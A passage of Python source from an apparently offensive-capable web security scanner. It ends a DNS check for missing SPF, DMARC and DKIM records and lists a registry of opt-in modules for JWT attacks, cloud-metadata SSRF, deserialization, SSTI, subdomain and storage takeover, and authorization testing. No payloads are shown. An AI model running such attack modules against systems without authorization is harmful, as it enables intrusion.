        by_host: dict[str, dict[str, list[str]]] = {}
        for r in dns:
            host = str(r.get("asset_value") or "")
            rtype = str(r.get("record_type") or "")
            value = str(r.get("value") or "")
            by_host.setdefault(host, {}).setdefault(rtype, []).append(value)
        evidence, findings = [], []
        for host, types in by_host.items():
            for rtype, (marker, severity, cwe, remediation, refs) in \
                    _EMAIL_REQUIRED.items():
                values = types.get(rtype, [])
                present = any(marker.lower() in " ".join(values).lower()
                              for _ in [0])
                if present:
                    continue
                evidence.append(_ev(
                    host, f"missing {rtype}", host,
                    {"record_type": rtype}, severity, 65, "email"))
                findings.append(_finding(
                    f"Missing {rtype} for {host}",
                    f"No {rtype} record was detected for {host}.", severity, 60,
                    host, cwe, remediation, refs,
                    len(evidence) - 1))
        return ModuleOutput(status="completed", score=10 if findings else 0,
                            details={"hosts": len(by_host)},
                            evidence=evidence, findings=findings)


MODULES = [
    SecurityModule("openapi-ingest", "OpenAPI/Swagger ingestion", "1.0", [],
                   ["http"], "information-disclosure", ["subdomain"],
                   OpenApiIngestChecks()),
    SecurityModule("content-discovery", "Backup/source content discovery", "1.0",
                   [], ["http"], "misconfiguration", ["subdomain"],
                   ContentDiscoveryChecks()),
    SecurityModule("cms-pack", "CMS/framework exposure pack", "1.0", [], ["http"],
                   "misconfiguration", ["subdomain"], CmsPackChecks()),
    SecurityModule("pii-sweep", "PII / secret sweep (offline)", "1.0", [],
                   ["http"], "information-disclosure", ["subdomain"],
                   PiiSweepChecks()),
    SecurityModule("takeover-enrich", "Dangling-CNAME enrichment", "1.0", [],
                   ["http"], "takeover", ["subdomain"], TakeoverEnrichChecks()),
    SecurityModule("takeover-verify", "Takeover verification (opt-in)", "1.0", [],
                   ["http"], "takeover", ["subdomain"], TakeoverVerifyChecks()),
    SecurityModule("jwt-attacks", "JWT weak-secret / header attacks", "1.0", [],
                   ["http"], "cryptography", ["subdomain"], JwtAttackChecks()),
    SecurityModule("ssrf-depth", "SSRF metadata depth (opt-in)", "1.0", [],
                   ["http"], "injection", ["subdomain"], SsrfDepthChecks()),
    SecurityModule("dns-deep", "DNS AXFR (opt-in)", "1.0", [], ["dns"],
                   "misconfiguration", ["subdomain"], DnsDeepChecks()),
    SecurityModule("dns-email", "Email auth depth (SPF/DMARC/DKIM)", "1.0", [],
                   ["dns"], "misconfiguration", ["subdomain"], DnsEmailChecks()),
    SecurityModule("storage-probe", "Cloud storage exposure (opt-in)", "1.0", [],
                    ["http"], "misconfiguration", ["subdomain"],
                    StorageProbeChecks()),
    SecurityModule("storage-takeover", "Cloud storage takeover (opt-in)", "1.0", [],
                    ["http"], "takeover", ["subdomain"],
                    StorageTakeoverChecks()),
    SecurityModule("deserialization", "Deserialization gadget chains (opt-in)", "1.0", [],
                    ["http"], "injection", ["subdomain"],
                    DeserializationChecks()),
    SecurityModule("oauth-attacks", "OAuth/OIDC flaw detection (opt-in)", "1.0", [],
                    ["http"], "authentication", ["subdomain"],
                    OAuthAttackChecks()),
    SecurityModule("graphql-schema", "GraphQL schema enumeration & introspection (opt-in)", "1.0", [],
                    ["http"], "information-disclosure", ["subdomain"],
                    GraphQLSchemaChecks()),
    SecurityModule("api-testing", "OpenAPI/Swagger endpoint security testing (opt-in)", "1.0", [],
                    ["http"], "authorization", ["subdomain"],
                    ApiTestingChecks()),
    SecurityModule("api-bola", "BOLA & property-level auth testing (opt-in)", "1.0", [],
                    ["http"], "authorization", ["subdomain"],
                    ApiBolaChecks()),
    SecurityModule("cloud-native", "Kubernetes/Docker/Registry exposure (opt-in)", "1.0", [],
                    ["http"], "misconfiguration", ["subdomain"],
                    CloudNativeChecks()),
    SecurityModule("crown-jewel", "High-value asset identification (opt-in)", "1.0", [],
                    ["http"], "information-disclosure", ["subdomain"],
                    CrownJewelChecks()),
    SecurityModule("asset-graph", "Asset relationship graph (opt-in)", "1.0", [],
                    ["http"], "information-disclosure", ["subdomain"],
                    AssetGraphChecks()),
    SecurityModule("email-takeover", "Email provider subdomain takeover (opt-in)", "1.0", [],
                    ["http", "dns"], "takeover", ["subdomain"],
                    EmailTakeoverChecks()),
    SecurityModule("dnssec", "DNSSEC validation and analysis (opt-in)", "1.0", [],
                    ["dns"], "cryptography", ["subdomain"],
                    DnssecChecks()),
    SecurityModule("fastflux-dga", "Fast Flux and DGA detection (opt-in)", "1.0", [],
                    ["dns"], "malware", ["subdomain"],
                    FastFluxDgaChecks()),
    SecurityModule("cname-chain", "CNAME chain loop detection and hijacking risk (opt-in)", "1.0", [],
                    ["dns"], "misconfiguration", ["subdomain"],
                    CnameChainChecks()),
    SecurityModule("ssti", "Server-Side Template Injection advanced payloads (opt-in)", "1.0", [],
                    ["http"], "injection", ["subdomain"],
                    SstiChecks()),
    SecurityModule("prototype-pollution", "Prototype Pollution detection (opt-in)", "1.0", [],
                    ["http"], "injection", ["subdomain"],
                    PrototypePollutionChecks()),
    SecurityModule("mass-assignment", "Mass Assignment and Rate Limit Bypass (opt-in)", "1.0", [],
                    ["http"], "authorization", ["subdomain"],
                    MassAssignmentChecks()),
    SecurityModule("saml-sso", "SAML/SSO vulnerability testing (opt-in)", "1.0", [],
                    ["http"], "authentication", ["subdomain"],
                    SamlSsoChecks()),
    SecurityModule("websocket-security", "Enhanced WebSocket security testing (opt-in)", "1.0", [],
                    ["http"], "websocket", ["subdomain"],
                    WebSocketSecurityChecks()),
    SecurityModule("dom-xss", "DOM-based XSS and postMessage testing (opt-in)", "1.0", [],
                    ["http"], "xss", ["subdomain"],
                    DomXssChecks()),
    SecurityModule("executive-reporting", "Executive reporting and risk posture assessment", "1.0", [],
                    ["http"], "reporting", ["subdomain"],
                    ExecutiveReportingChecks()),
    SecurityModule("biz-logic", "Business logic tampering (opt-in)", "1.0", [],
                   ["http"], "business-logic", ["subdomain"], BizLogicChecks()),
    SecurityModule("ssrf-metadata", "Cloud metadata SSRF takeover (opt-in)", "1.0", [],
                   ["http"], "injection", ["subdomain"], SsrfMetadataChecks()),
]